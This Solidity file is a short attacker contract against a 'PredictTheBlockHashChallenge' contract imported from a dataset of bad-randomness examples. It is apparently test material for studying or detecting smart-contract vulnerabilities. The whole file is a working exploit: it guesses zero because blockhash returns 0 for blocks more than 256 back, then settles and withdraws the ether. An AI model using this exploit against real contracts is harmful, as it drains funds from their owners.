pragma solidity ^0.4.24;

import "../dataset/bad_randomness/old_blockhash.sol";

contract OldBlockHashAttacker {
    PredictTheBlockHashChallenge public target;

    constructor(address _target) public payable {
        target = PredictTheBlockHashChallenge(_target);
    }

    function lockIn() public {
        // Guess zero: blockhash() returns 0 for blocks older than 256 blocks.
        target.lockInGuess.value(1 ether)(bytes32(0));
    }

    function attack() public {
        target.settle();
    }

    function collect() public {
        msg.sender.transfer(address(this).balance);
    }

    function () public payable {}
}
